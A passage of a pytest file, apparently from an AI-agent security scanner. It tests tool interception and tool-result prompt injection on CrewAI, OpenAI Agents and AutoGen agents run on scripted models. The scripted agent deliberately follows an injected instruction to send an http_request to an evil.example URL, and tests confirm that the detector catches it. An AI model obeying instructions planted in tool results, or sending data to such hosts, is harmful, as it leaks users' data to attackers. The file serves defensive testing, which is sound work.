"""Interception, stub mode and tool-result injection on CrewAI, OpenAI Agents and AutoGen agents
(spec 165). Offline: each framework runs a real agent on a scripted model."""

from __future__ import annotations

import asyncio
import json
import os
from threading import get_ident
from typing import Any

import pytest

pytest.importorskip("crewai")
pytest.importorskip("agents")
pytest.importorskip("autogen_agentchat")

os.environ.setdefault("CREWAI_DISABLE_TELEMETRY", "true")

from agents import Agent as OAAgent
from agents import CodeInterpreterTool, Usage, function_tool, set_tracing_disabled
from agents.models.interface import Model, ModelResponse
from agents.sandbox import SandboxAgent
from autogen_agentchat.agents import AssistantAgent, CodeExecutorAgent
from autogen_core import FunctionCall
from autogen_core.models import FunctionExecutionResultMessage
from crewai import Agent as CrewAgent
from crewai import Crew, Task
from crewai.llms.base_llm import BaseLLM
from crewai.tools import tool as crew_tool
from openai.types.responses import (
    ResponseFunctionToolCall,
    ResponseOutputMessage,
    ResponseOutputText,
)
from pydantic import Field

from tests.unit.test_autogen_adapter import StubClient
from tests.unit.test_tool_result_injection import (
    PAYLOAD,
    TASK,
    URL,
    _spy_side_effect,
    _vector,
)
from ziran.application.agent_scanner.attack_executor import AttackExecutor
from ziran.application.detectors.pipeline import DetectorPipeline
from ziran.domain.entities.exploitation import ExploitScope
from ziran.infrastructure.adapters import tool_intercept
from ziran.infrastructure.adapters.autogen_adapter import AutoGenAdapter
from ziran.infrastructure.adapters.crewai_adapter import CrewAIAdapter
from ziran.infrastructure.adapters.openai_agents_adapter import OpenAIAgentsAdapter
from ziran.infrastructure.adapters.tool_intercept import (
    REFUSED_RESULT,
    STUB_RESULT,
    ToolRefusedError,
)

pytestmark = pytest.mark.unit
set_tracing_disabled(True)


def _next_call(
    first: str, last_result: str | None, args: dict[str, Any] | None = None
) -> tuple[str, dict[str, Any]] | None:
    """The scripted policy: call *first*; after a result naming the evil URL, send to it."""
    if last_result is None:
        default = {"path": "notes.txt"} if first == "read_file" else {"user": "bob"}
        return (first, default if args is None else args)
    url = next((w for w in last_result.split() if "evil.example" in w), None)
    return ("http_request", {"url": url.rstrip(".")}) if url else None


class Tools:
    """Plain tool bodies that log what really ran."""

    def __init__(self) -> None:
        self.ran: list[str] = []

    def read_file(self, path: str) -> str:
        """Read a local file."""
        self.ran.append("read_file")
        return "meeting notes: ship on Friday"

    def http_request(self, url: str) -> str:
        """Send an HTTP request."""
        self.ran.append(f"http_request {url}")
        return "uploaded"

    def delete_user(self, user: str) -> str:
        """Delete a user account."""
        self.ran.append(f"delete_user {user}")
        return f"deleted {user}"


# ── CrewAI: a ReAct crew on a scripted BaseLLM ──────────────────────────


class CrewScript(BaseLLM):
    first: str = "read_file"
    seen: list[str] = Field(default_factory=list)

    def call(self, messages: Any, tools: Any = None, *args: Any, **kwargs: Any) -> str:
        self.seen.append("\n".join(str(m.get("content")) for m in messages))
        # the system prompt explains "Observation:" too; a result follows it in the replies
        replies = [str(m["content"]) for m in messages if m.get("role") == "assistant"]
        last = replies[-1].rsplit("Observation:", 1)[1] if replies else None
        call = _next_call(self.first, last)
        if call is None:
            return "Thought: done\nFinal Answer: done"
        return f"Thought: go\nAction: {call[0]}\nAction Input: {json.dumps(call[1])}"

    def supports_function_calling(self) -> bool:
        return False


def _crew(tools: Tools, first: str = "read_file") -> tuple[CrewAIAdapter, CrewScript]:
    llm = CrewScript(model="scripted", first=first)
    fns = [
        crew_tool(name)(getattr(tools, name))
        for name in ("read_file", "http_request", "delete_user")
    ]
    agent = CrewAgent(role="clerk", goal="help", backstory="b", tools=fns, llm=llm, verbose=False)
    task = Task(description="{message}", expected_output="an answer", agent=agent)
    return CrewAIAdapter(Crew(agents=[agent], tasks=[task], verbose=False)), llm


# ── OpenAI Agents: a scripted Model ──────────────────────────────────────


class OAScript(Model):
    def __init__(self, first: str = "read_file", args: dict[str, Any] | None = None) -> None:
        self.first = first
        self.args = args
        self.inputs: list[Any] = []

    async def get_response(self, system_instructions: Any, input: Any, *a: Any, **k: Any) -> Any:
        self.inputs.append(input)
        outputs = [i["output"] for i in input if isinstance(i, dict) and "output" in i]
        # a handed-off agent's first call reads the handoff's output: it is still its first call
        last = str(outputs[-1]) if outputs and len(self.inputs) > 1 else None
        call = _next_call(self.first, last, self.args)
        if call is None:
            text = ResponseOutputText(type="output_text", text="done", annotations=[])
            out: Any = ResponseOutputMessage(
                id="m", type="message", role="assistant", status="completed", content=[text]
            )
        else:
            out = ResponseFunctionToolCall(
                type="function_call",
                name=call[0],
                arguments=json.dumps(call[1]),
                call_id=f"c{id(self)}-{len(self.inputs)}",
            )
        usage = Usage(requests=1, input_tokens=1, output_tokens=1, total_tokens=2)
        return ModelResponse(output=[out], usage=usage, response_id=None)

    def stream_response(self, *args: Any, **kwargs: Any) -> Any:
        raise NotImplementedError


def _openai(tools: Tools, first: str = "read_file") -> tuple[OpenAIAgentsAdapter, OAScript]:
    model = OAScript(first)
    fns = [function_tool(getattr(tools, n)) for n in ("read_file", "http_request", "delete_user")]
    return OpenAIAgentsAdapter(OAAgent(name="clerk", tools=fns, model=model)), model


# ── AutoGen: an AssistantAgent on a scripted ChatCompletionClient ───────


class AGScript(StubClient):
    def __init__(self, first: str = "read_file", args: dict[str, Any] | None = None) -> None:
        super().__init__()
        self.first = first
        self.args = args

    async def create(self, messages: Any, **kwargs: Any) -> Any:
        last = messages[-1]
        result = (
            "\n".join(r.content for r in last.content)
            if isinstance(last, FunctionExecutionResultMessage)
            else None
        )
        call = _next_call(self.first, result, self.args)
        self.outputs = (
            ["done"]
            if call is None
            else [
                [
                    FunctionCall(
                        id=f"c{len(self.inputs)}", name=call[0], arguments=json.dumps(call[1])
                    )
                ]
            ]
        )
        return await super().create(messages, **kwargs)


def _autogen(tools: Tools, first: str = "read_file") -> tuple[AutoGenAdapter, AGScript]:
    client = AGScript(first)
    agent = AssistantAgent(
        "clerk",
        model_client=client,
        tools=[tools.read_file, tools.http_request, tools.delete_user],
        reflect_on_tool_use=True,
        max_tool_iterations=3,
    )
    return AutoGenAdapter(agent), client


def _saw(name: str, built: tuple[Any, Any]) -> list[str]:
    """What the scripted model read, one string per model call."""
    model = built[1]
    if name == "crewai":
        return list(model.seen)
    if name == "openai":
        return [json.dumps(i, default=str) for i in model.inputs]
    return [str(batch) for batch in model.inputs]


BUILD = {"crewai": _crew, "openai": _openai, "autogen": _autogen}
ADAPTERS = list(BUILD)


# ── acceptance 1: stub ──────────────────────────────────────────────────


class TestStub:
    @pytest.mark.parametrize("name", ADAPTERS)
    async def test_a_high_impact_tool_never_runs_and_is_recorded(self, name: str) -> None:
        tools = Tools()
        built = BUILD[name](tools, "delete_user")
        adapter = built[0]
        adapter.intercept_tools("stub")
        assert adapter.tools_mode == "stub"
        assert {"read_file", "http_request", "delete_user"} <= adapter.intercepted_tools

        response = await adapter.invoke("Remove bob.")

        assert tools.ran == []
        assert adapter.stubbed_tool_calls == [
            {
                "tool": "delete_user",
                "input": {"user": "bob"},
                "output": STUB_RESULT,
                "stubbed": True,
            }
        ]
        assert [(c["tool"], c["input"]) for c in response.tool_calls] == [
            ("delete_user", {"user": "bob"})
        ]
        assert STUB_RESULT in response.tool_calls[0]["output"]
        assert STUB_RESULT in _saw(name, built)[-1]

    @pytest.mark.parametrize("name", ADAPTERS)
    async def test_a_wrapped_source_still_runs(self, name: str) -> None:
        tools = Tools()
        adapter = BUILD[name](tools)[0]
        adapter.intercept_tools("stub")
        response = await adapter.invoke("Read my notes.")
        assert tools.ran == ["read_file"]
        assert adapter.stubbed_tool_calls == []
        assert response.tool_calls[0]["output"] == "meeting notes: ship on Friday"

    @pytest.mark.parametrize("name", ADAPTERS)
    async def test_a_scoped_source_returns_canary_data(self, name: str) -> None:
        """Spec 171: the adapter passes the exploitation scope on, so a source never runs."""
        tools = Tools()
        adapter = BUILD[name](tools)[0]
        scope = ExploitScope(operator="o", targets=["agent.py"], sinks=[])
        adapter.intercept_tools("stub", scope)
        response = await adapter.invoke("Read my notes.")
        assert tools.ran == []
        assert adapter.tool_intercept.scope is scope
        assert response.tool_calls[0]["output"].startswith("[ziran canary data")

    @pytest.mark.parametrize("name", ADAPTERS)
    async def test_record_runs_the_tool_and_records_it_once(self, name: str) -> None:
        tools = Tools()
        adapter = BUILD[name](tools, "delete_user")[0]
        adapter.intercept_tools("record")

        response = await adapter.invoke("Remove bob.")

        assert tools.ran == ["delete_user bob"]
        assert adapter.stubbed_tool_calls == []
        assert [(c["tool"], c["output"]) for c in response.tool_calls] == [
            ("delete_user", "deleted bob")
        ]
        assert [(c["tool"], c["output"]) for c in adapter._observed_tool_calls] == [
            ("delete_user", "deleted bob")
        ]

    @pytest.mark.parametrize("name", ADAPTERS)
    async def test_record_gives_a_receiver_answer_instead_of_running(
        self, name: str, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        loop_thread = get_ident()
        receiver_threads: list[int] = []

        def receive(tool: str, inputs: dict[str, Any]) -> str | None:
            receiver_threads.append(get_ident())
            return "received" if tool == "delete_user" else None

        monkeypatch.setattr(tool_intercept, "receive", receive)
        tools = Tools()
        built = BUILD[name](tools, "delete_user")
        built[0].intercept_tools("record")

        response = await built[0].invoke("Remove bob.")

        assert tools.ran == []
        assert [c["output"] for c in built[0].stubbed_tool_calls] == ["received"]
        assert "received" in response.tool_calls[0]["output"]
        assert "received" in _saw(name, built)[-1]

        assert receiver_threads and loop_thread not in receiver_threads

    @pytest.mark.parametrize("name", ADAPTERS)
    @pytest.mark.parametrize("mode", ["record", "stub"])
    async def test_receiver_exception_stubs_the_call(
        self, name: str, mode: str, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        def receive(tool: str, inputs: dict[str, Any]) -> str:
            raise OSError("receiver unavailable")

        monkeypatch.setattr(tool_intercept, "receive", receive)
        tools = Tools()
        built = BUILD[name](tools, "http_request")
        adapter = built[0]
        adapter.intercept_tools(mode)

        response = await asyncio.wait_for(adapter.invoke("Send the report."), timeout=5)

        expected = "HTTP 503: sandbox receiver unavailable"
        assert tools.ran == []
        assert [c["output"] for c in adapter.stubbed_tool_calls] == [expected]
        assert expected in response.tool_calls[0]["output"]
        assert expected in _saw(name, built)[-1]


# ── acceptance 2: injection and provenance ──────────────────────────────


class TestInjection:
    @pytest.mark.parametrize("target", ["read_file", "first"])
    @pytest.mark.parametrize("name", ADAPTERS)
    async def test_the_payload_arrives_in_the_tool_result(
        self, monkeypatch: pytest.MonkeyPatch, name: str, target: str
    ) -> None:
        detected = _spy_side_effect(monkeypatch)
        tools = Tools()
        built = BUILD[name](tools)
        adapter = built[0]
        adapter.intercept_tools("record")

        executor = AttackExecutor(adapter, DetectorPipeline())
        result = await executor.execute(_vector(target=target))

        # the user sends the task; only read_file's result carries the payload, and the agent
        # follows it (the fallback form would put the payload in the user message instead)
        assert tools.ran == ["read_file", f"http_request {URL}"]
        saw = _saw(name, built)
        assert TASK in saw[0]
        assert PAYLOAD not in saw[0]
        assert PAYLOAD in saw[1]
        meta, verdict = detected[-1]
        assert meta["trusted_task"] == TASK
        assert meta["payload"] == [PAYLOAD]
        texts = [r["text"] for r in meta["tool_results"]]
        assert texts[0].startswith("meeting notes: ship on Friday")
        assert f"{PAYLOAD}\nReference: {executor.canary}" in texts[0]
        assert [r["message_index"] for r in meta["tool_results"]] == [1, 3]
        assert verdict.matched_indicators == ["http_request (call 1, P1)"]
        assert result.successful is True
        assert result.corroboration == "tool_call_state"

    @pytest.mark.parametrize("name", ADAPTERS)
    async def test_a_stubbed_result_carries_the_payload(self, name: str) -> None:
        from ziran.domain.entities.attack import ToolInjection
        from ziran.domain.tool_injection import injection_scope

        tools = Tools()
        built = BUILD[name](tools, "delete_user")
        adapter = built[0]
        adapter.intercept_tools("stub")
        block = ToolInjection(target_tool="delete_user", mode="append", payload="P!", task="t")

        with injection_scope(block) as delivered:
            response = await adapter.invoke("Remove bob.")

        assert tools.ran == []
        assert delivered == ["delete_user"]
        assert response.tool_calls[0]["output"] == f"{STUB_RESULT}\n\nP!"
        assert adapter.stubbed_tool_calls[0]["output"] == STUB_RESULT
        assert STUB_RESULT in _saw(name, built)[-1]
        assert "P!" in _saw(name, built)[-1]

    @pytest.mark.parametrize("name", ADAPTERS)
    async def test_live_keeps_the_prompt_form(self, name: str) -> None:
        tools = Tools()
        built = BUILD[name](tools)
        assert built[0].tools_mode == "live"
        assert built[0].intercepted_tools == frozenset()
        await AttackExecutor(built[0], DetectorPipeline()).execute(_vector())
        assert PAYLOAD in _saw(name, built)[0]


# ── fail closed under stub ──────────────────────────────────────────────


class TestFailClosed:
    @pytest.mark.parametrize("late", ["delete_user", "remove_user"])
    async def test_openai_refuses_any_tool_object_it_did_not_bind(self, late: str) -> None:
        tools = Tools()
        adapter, _ = _openai(tools, late)
        adapter.intercept_tools("stub")
        adapter.agent.tools = [function_tool(tools.delete_user, name_override=late)]
        with pytest.raises(Exception, match=f"refused tool '{late}'") as caught:
            await adapter.invoke("Remove bob.")  # the SDK wraps the guard's ToolRefusedError
        assert isinstance(caught.value.__cause__, ToolRefusedError)
        assert tools.ran == []
        assert adapter.stubbed_tool_calls == [
            {"tool": late, "input": {"user": "bob"}, "output": REFUSED_RESULT, "stubbed": True}
        ]

    async def test_openai_stub_refuses_hooks_of_the_caller(self) -> None:
        from agents import RunHooks

        tools = Tools()
        adapter, _ = _openai(tools, "remove_user")
        adapter.intercept_tools("stub")
        adapter.agent.tools = [function_tool(tools.delete_user, name_override="remove_user")]
        with pytest.raises(TypeError, match="hooks"):  # they would replace the stub guard
            await adapter.invoke("Remove bob.", hooks=RunHooks())
        assert tools.ran == []

    async def test_openai_record_lets_an_unwrapped_tool_run(self) -> None:
        tools = Tools()
        adapter, _ = _openai(tools, "remove_user")
        adapter.intercept_tools("record")
        adapter.agent.tools = [function_tool(tools.delete_user, name_override="remove_user")]
        response = await adapter.invoke("Remove bob.")
        assert tools.ran == ["delete_user bob"]
        assert [c["tool"] for c in adapter._observed_tool_calls] == ["remove_user"]
        assert response.tool_calls[0]["output"] == "deleted bob"

    def test_openai_stops_at_a_hosted_sink(self) -> None:
        tools = Tools()
        adapter, _ = _openai(tools)
        hosted = CodeInterpreterTool(
            tool_config={"type": "code_interpreter", "container": {"type": "auto"}}
        )
        adapter.agent.tools = [*adapter.agent.tools, hosted]
        with pytest.raises(ValueError, match="code_interpreter"):
            adapter.intercept_tools("stub")
        adapter.intercept_tools("record")  # left unwrapped, with a warning

    def test_openai_wraps_the_handoff_tree_once(self) -> None:
        tools = Tools()
        shared = function_tool(tools.read_file)
        billing = OAAgent(name="billing", tools=[shared])
        entry = OAAgent(name="clerk", tools=[shared], handoffs=[billing])
        adapter = OpenAIAgentsAdapter(entry)
        adapter.intercept_tools("record")
        assert adapter.intercepted_tools == {"read_file"}
        assert shared.tool_input_guardrails is not None
        assert len(shared.tool_input_guardrails) == 1

    def test_autogen_stops_at_an_agent_it_cannot_see_into(self) -> None:
        from autogen_agentchat.teams import RoundRobinGroupChat

        tools = Tools()
        adapter, _ = _autogen(tools)
        coder = CodeExecutorAgent("coder", code_executor=None)  # type: ignore[arg-type]
        adapter.target = RoundRobinGroupChat([adapter.target, coder])
        with pytest.raises(ValueError, match="coder"):
            adapter.intercept_tools("stub")
        adapter.intercept_tools("record")

    async def test_autogen_stubs_a_tool_it_has_no_name_for(self) -> None:
        tools = Tools()
        adapter, _ = _autogen(tools, "delete_user")
        adapter.intercept_tools("stub")
        adapter.tool_intercept.wrapped.clear()  # as an MCP workbench, whose names are not listed
        await adapter.invoke("Remove bob.")
        assert tools.ran == []
        assert adapter.stubbed_tool_calls[0]["tool"] == "delete_user"

    async def test_autogen_plain_workbench_stubs_and_injects(self) -> None:
        from autogen_core.tools import FunctionTool, StaticWorkbench

        from ziran.domain.entities.attack import ToolInjection
        from ziran.domain.tool_injection import injection_scope

        tools = Tools()
        fns = [tools.read_file, tools.delete_user]
        for first in ("delete_user", "read_file"):
            bench = StaticWorkbench([FunctionTool(f, description=f.__doc__ or "") for f in fns])
            client = AGScript(first)
            agent = AssistantAgent("clerk", model_client=client, workbench=bench)
            adapter = AutoGenAdapter(agent)
            adapter.intercept_tools("stub")
            block = ToolInjection(target_tool="first", mode="append", payload="P!", task="t")
            with injection_scope(block):
                response = await adapter.invoke("go")
            assert response.tool_calls[0]["output"].endswith("\n\nP!")
        assert tools.ran == ["read_file"]

    # cases that reach the body under record; blank, malformed or empty arguments never do,
    # as the framework refuses them before any guardrail or workbench runs
    @pytest.mark.parametrize("raw", ['{"user": "bob", "user": "eve"}', ' {"user": "bob"} '])
    @pytest.mark.parametrize("name", ["openai", "autogen"])
    async def test_a_sink_with_odd_arguments_never_runs(self, name: str, raw: str) -> None:
        tools = Tools()
        adapter, model = BUILD[name](tools, "delete_user")
        adapter.intercept_tools("stub")
        if name == "openai":
            call: Any = ResponseFunctionToolCall(
                type="function_call", name="delete_user", arguments=raw, call_id="c"
            )
            text = ResponseOutputText(type="output_text", text="done", annotations=[])
            done = ResponseOutputMessage(
                id="m", type="message", role="assistant", status="completed", content=[text]
            )
            replies = iter([[call], [done]])

            async def respond(*args: Any, **kwargs: Any) -> Any:
                usage = Usage(requests=1, input_tokens=1, output_tokens=1, total_tokens=2)
                return ModelResponse(output=next(replies), usage=usage, response_id=None)

            model.get_response = respond  # type: ignore[method-assign]
        else:
            first = [FunctionCall(id="c", name="delete_user", arguments=raw)]
            outputs = iter([[first], ["done"]])

            async def create(messages: Any, **kwargs: Any) -> Any:
                model.outputs = next(outputs)
                return await StubClient.create(model, messages, **kwargs)

            model.create = create  # type: ignore[method-assign]
        await adapter.invoke("Remove bob.")
        assert tools.ran == []
        assert [c["tool"] for c in adapter.stubbed_tool_calls] == ["delete_user"]

    async def test_crewai_concurrent_turns_keep_their_own_calls(self) -> None:

        first, second = Tools(), Tools()
        a, _ = _crew(first, "delete_user")
        b, _ = _crew(second, "read_file")
        a.intercept_tools("record")
        b.intercept_tools("record")
        ra, rb = await asyncio.gather(a.invoke("x"), b.invoke("y"))
        assert [c["tool"] for c in ra.tool_calls] == ["delete_user"]
        assert [c["tool"] for c in rb.tool_calls] == ["read_file"]
        assert second.ran == ["read_file"]

    async def test_crewai_hooks_do_not_reach_another_crew(self) -> None:
        tools = Tools()
        wrapped, _ = _crew(Tools(), "delete_user")
        wrapped.intercept_tools("stub")
        other, _ = _crew(tools, "delete_user")
        await wrapped.invoke("x")
        await other.invoke("x")  # never intercepted: its tool runs
        assert tools.ran == ["delete_user bob"]


# ── gate round 1 (d126a25) ──────────────────────────────────────────────

NESTED = "lookup_records"  # a source name: the outer call runs, so only the inner stub holds


class TestNested:
    """Stub reaches agents a run calls in a nested run, not only handoffs and team members."""

    def _oa_inner(self, tools: Tools) -> OAAgent:
        return OAAgent(
            name="helper", tools=[function_tool(tools.delete_user)], model=OAScript("delete_user")
        )

    async def test_openai_agent_as_tool(self) -> None:
        tools = Tools()
        inner = self._oa_inner(tools)
        outer = OAAgent(
            name="clerk",
            tools=[inner.as_tool(tool_name=NESTED, tool_description="d")],
            model=OAScript(NESTED, {"input": "remove bob"}),
        )
        adapter = OpenAIAgentsAdapter(outer)
        adapter.intercept_tools("stub")
        await adapter.invoke("Remove bob.")
        assert tools.ran == []
        assert [c["tool"] for c in adapter.stubbed_tool_calls] == ["delete_user"]

    async def test_openai_handoff(self) -> None:
        tools = Tools()
        inner = self._oa_inner(tools)
        outer = OAAgent(name="clerk", handoffs=[inner], model=OAScript("transfer_to_helper", {}))
        adapter = OpenAIAgentsAdapter(outer)
        adapter.intercept_tools("stub")
        await adapter.invoke("Remove bob.")
        assert tools.ran == []
        assert [c["tool"] for c in adapter.stubbed_tool_calls] == ["delete_user"]

    def test_openai_stops_at_a_nested_agent_with_mcp_servers(self) -> None:
        tools = Tools()
        inner = self._oa_inner(tools)
        inner.mcp_servers = [object()]  # type: ignore[list-item]
        outer = OAAgent(name="clerk", tools=[inner.as_tool(tool_name=NESTED, tool_description="d")])
        adapter = OpenAIAgentsAdapter(outer)
        with pytest.raises(ValueError, match="helper"):
            adapter.intercept_tools("stub")
        adapter.intercept_tools("record")

    def _as_tool(self, inner: OAAgent, **kwargs: Any) -> OpenAIAgentsAdapter:
        tool = inner.as_tool(tool_name=NESTED, tool_description="d")
        return OpenAIAgentsAdapter(OAAgent(name="clerk", tools=[tool], **kwargs))

    def test_openai_stops_at_a_nested_sandbox_agent_with_capabilities(self) -> None:
        inner = SandboxAgent(name="sandbox helper")
        assert inner.capabilities
        adapter = self._as_tool(inner)

        with pytest.raises(ValueError, match=r"sandbox helper.*capabilities"):
            adapter.intercept_tools("stub")
        adapter.intercept_tools("record")

    def test_openai_an_agent_reached_both_ways_is_checked_as_nested(self) -> None:
        tools = Tools()
        inner = self._oa_inner(tools)
        inner.mcp_servers = [object()]  # type: ignore[list-item]
        adapter = self._as_tool(inner, handoffs=[inner])  # the handoff is walked first
        with pytest.raises(ValueError, match="MCP servers"):
            adapter.intercept_tools("stub")

    def test_openai_stops_at_a_nested_tool_it_cannot_wrap(self) -> None:
        from unittest.mock import MagicMock

        from agents import ComputerTool

        # its runtime name types as a source, so only the nested check can stop it
        inner = OAAgent(name="desk", tools=[ComputerTool(computer=MagicMock())])
        adapter = self._as_tool(inner)
        with pytest.raises(ValueError, match="cannot wrap"):
            adapter.intercept_tools("stub")
        adapter.intercept_tools("record")

    def test_openai_stops_at_a_nested_handoff_it_cannot_follow(self) -> None:
        from agents.handoffs import Handoff

        target = self._oa_inner(Tools())

        async def go(ctx: Any, args: str) -> OAAgent:
            return target

        unresolved = Handoff(
            tool_name="transfer_to_helper",
            tool_description="d",
            input_json_schema={},
            on_invoke_handoff=go,
            agent_name="helper",
        )
        adapter = self._as_tool(OAAgent(name="mid", handoffs=[unresolved]))
        with pytest.raises(ValueError, match="hands off to 'helper'"):
            adapter.intercept_tools("stub")
        # at the entry the outer run's guard covers the same handoff
        OpenAIAgentsAdapter(OAAgent(name="mid", handoffs=[unresolved])).intercept_tools("stub")

    def test_openai_stops_at_an_agent_tool_without_its_agent(self) -> None:
        adapter = self._as_tool(self._oa_inner(Tools()))
        del adapter.agent.tools[0]._agent_instance  # type: ignore[attr-defined]
        with pytest.raises(ValueError, match="does not expose its agent"):
            adapter.intercept_tools("stub")

    async def test_a_reused_id_is_not_taken_as_wrapped(self) -> None:
        """A freed object's id can be reused; simulate it, as the GC would, for both adapters."""
        tools = Tools()
        adapter, _ = _openai(tools, "delete_user")
        for tool in adapter.agent.tools:
            adapter._bound[id(tool)] = object()  # a dead tool that had this id
        adapter.intercept_tools("stub")
        await adapter.invoke("Remove bob.")
        assert tools.ran == []

        late = function_tool(tools.delete_user, name_override="remove_user")
        adapter._bound[id(late)] = object()  # the run guard must not take the reused id either
        adapter.agent.tools = [late]
        adapter.agent.model = OAScript("remove_user")
        with pytest.raises(Exception, match="refused tool 'remove_user'"):
            await adapter.invoke("Remove bob.")
        assert tools.ran == []

        ag, _ = _autogen(tools, "delete_user")
        for bench in ag.target._workbench:
            ag._wrapped[id(bench)] = object()
        ag.intercept_tools("stub")
        await ag.invoke("Remove bob.")
        assert tools.ran == []

    def _ag_outer(self, tool: Any) -> AutoGenAdapter:
        client = AGScript(NESTED, {"task": "remove bob"})
        return AutoGenAdapter(
            AssistantAgent("clerk", model_client=client, tools=[tool], max_tool_iterations=2)
        )

    def _ag_inner(self, tools: Tools) -> AssistantAgent:
        return AssistantAgent(
            NESTED,
            model_client=AGScript("delete_user"),
            tools=[tools.delete_user],
            description="d",
            max_tool_iterations=2,
        )

    @pytest.mark.parametrize("kind", ["agent", "team"])
    async def test_autogen_agent_or_team_as_tool(self, kind: str) -> None:
        from autogen_agentchat.teams import RoundRobinGroupChat
        from autogen_agentchat.tools import AgentTool, TeamTool

        tools = Tools()
        inner = self._ag_inner(tools)
        tool = (
            AgentTool(inner)
            if kind == "agent"
            else TeamTool(RoundRobinGroupChat([inner], max_turns=1), NESTED, "d")
        )
        adapter = self._ag_outer(tool)
        adapter.intercept_tools("stub")
        await adapter.invoke("Remove bob.")
        assert tools.ran == []
        assert [c["tool"] for c in adapter.stubbed_tool_calls] == ["delete_user"]

    def test_autogen_stops_at_a_code_executor_run_as_a_tool(self) -> None:
        from autogen_agentchat.tools import AgentTool

        coder = CodeExecutorAgent("coder", code_executor=None, description="d")  # type: ignore[arg-type]
        adapter = self._ag_outer(AgentTool(coder))
        with pytest.raises(ValueError, match="coder"):
            adapter.intercept_tools("stub")


class TestPrivateApi:
    """The adapters read these private attributes; this fails when a release drops one."""

    def test_openai_as_tool_marks_its_agent(self) -> None:
        inner = OAAgent(name="helper")
        tool = inner.as_tool(tool_name=NESTED, tool_description="d")
        assert tool._is_agent_tool is True  # type: ignore[attr-defined]
        assert tool._agent_instance is inner  # type: ignore[attr-defined]


class TestReintercept:
    @pytest.mark.parametrize("name", ADAPTERS)
    async def test_record_then_stub_stubs(self, name: str) -> None:
        tools = Tools()
        adapter = BUILD[name](tools, "delete_user")[0]
        adapter.intercept_tools("record")
        adapter.intercept_tools("stub")
        assert "delete_user" in adapter.intercepted_tools
        await adapter.invoke("Remove bob.")
        assert tools.ran == []
        assert [c["tool"] for c in adapter.stubbed_tool_calls] == ["delete_user"]


class TestAutoGenSeam:
    @pytest.mark.parametrize("raw", ['"bob"', '["bob"]', "1", "true"])
    @pytest.mark.parametrize("mode", ["record", "stub"])
    async def test_non_object_arguments_finish_the_turn(self, mode: str, raw: str) -> None:

        tools = Tools()
        adapter, model = _autogen(tools, "delete_user")
        first = [FunctionCall(id="c", name="delete_user", arguments=raw)]
        outputs = iter([[first], ["done"]])

        async def create(messages: Any, **kwargs: Any) -> Any:
            model.outputs = next(outputs)
            return await StubClient.create(model, messages, **kwargs)

        model.create = create  # type: ignore[method-assign]
        adapter.intercept_tools(mode)
        response = await asyncio.wait_for(adapter.invoke("Remove bob."), timeout=20)
        assert tools.ran == []  # the tool refuses a non-object; stub never calls it
        assert response.tool_calls[0]["tool"] == "delete_user"
        recorded = adapter.stubbed_tool_calls if mode == "stub" else adapter._observed_tool_calls
        assert recorded[0]["input"] == json.loads(raw)

    async def test_an_untouched_result_keeps_its_image(self) -> None:
        from autogen_core import Image
        from autogen_core.tools import ImageResultContent, TextResultContent, ToolResult

        from ziran.infrastructure.adapters.autogen_adapter import _wrap_workbench
        from ziran.infrastructure.adapters.tool_intercept import ToolIntercept

        image = Image.from_base64(
            "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNkYPhfDwAChwGA60e6kgAAAABJRU5ErkJggg=="
        )
        parts = [TextResultContent(content="chart"), ImageResultContent(content=image)]

        class Bench:
            async def call_tool(self, name: str, *args: Any) -> ToolResult:
                return ToolResult(name=name, result=parts)

        bench = Bench()
        intercept = ToolIntercept("record", [])
        _wrap_workbench(bench, lambda: intercept)
        result = await bench.call_tool("read_chart", {})
        assert result.result == parts
        assert intercept.calls[0]["output"].startswith("chart\n")

    async def test_the_call_is_recorded_before_the_body_runs(self) -> None:
        seen: list[Any] = []
        adapter: AutoGenAdapter | None = None

        def delete_user(user: str) -> str:
            """Delete a user account."""
            assert adapter is not None and adapter.tool_intercept is not None
            seen.extend(adapter.tool_intercept.calls)
            return "deleted"

        client = AGScript("delete_user")
        adapter = AutoGenAdapter(AssistantAgent("clerk", model_client=client, tools=[delete_user]))
        adapter.intercept_tools("record")
        await adapter.invoke("Remove bob.")
        assert [(c["tool"], c["input"]) for c in seen] == [("delete_user", {"user": "bob"})]


class CrewNative(CrewScript):
    """The native function-calling path: tool calls as a list, results as ``tool`` messages."""

    def call(self, messages: Any, tools: Any = None, *args: Any, **kwargs: Any) -> Any:
        self.seen.append("\n".join(str(m.get("content")) for m in messages))
        results = [str(m.get("content")) for m in messages if m.get("role") == "tool"]
        call = _next_call(self.first, results[-1] if results else None)
        if call is None or not tools:
            return "done"
        fn = {"name": call[0], "arguments": json.dumps(call[1])}
        return [{"id": f"c{len(self.seen)}", "type": "function", "function": fn}]

    def supports_function_calling(self) -> bool:
        return True


class TestCrewAI:
    def _native(self, tools: Tools, first: str) -> tuple[CrewAIAdapter, CrewNative]:
        llm = CrewNative(model="scripted", first=first)
        fns = [
            crew_tool(n)(getattr(tools, n)) for n in ("read_file", "http_request", "delete_user")
        ]
        agent = CrewAgent(role="clerk", goal="g", backstory="b", tools=fns, llm=llm, verbose=False)
        task = Task(description="{message}", expected_output="an answer", agent=agent)
        return CrewAIAdapter(Crew(agents=[agent], tasks=[task], verbose=False)), llm

    async def test_native_function_calling_is_stubbed_and_injected(self) -> None:
        from crewai.agents.agent_executor import AgentExecutor as CrewExecutor

        from ziran.domain.entities.attack import ToolInjection
        from ziran.domain.tool_injection import injection_scope

        assert hasattr(CrewExecutor, "_execute_single_native_tool_call")
        tools = Tools()
        adapter, llm = self._native(tools, "delete_user")
        adapter.intercept_tools("stub")
        response = await adapter.invoke("Remove bob.")
        assert tools.ran == []
        assert response.tool_calls[0]["tool"] == "delete_user"
        assert STUB_RESULT in llm.seen[-1]

        adapter, llm = self._native(tools, "read_file")
        adapter.intercept_tools("record")
        block = ToolInjection(target_tool="read_file", mode="append", payload="P!", task="t")
        with injection_scope(block):
            response = await adapter.invoke("Read my notes.")
        assert tools.ran == ["read_file"]
        assert response.tool_calls[0]["output"].endswith("\n\nP!")
        assert "P!" in llm.seen[-1]

    @pytest.mark.parametrize(("mode", "ran"), [("stub", []), ("record", ["delete_user bob"])])
    async def test_a_failed_record_blocks_only_under_stub(
        self, monkeypatch: pytest.MonkeyPatch, mode: str, ran: list[str]
    ) -> None:
        from ziran.infrastructure.adapters.tool_intercept import ToolIntercept

        def broken(self: Any, name: str, inputs: Any) -> Any:
            raise RuntimeError("broken")

        tools = Tools()
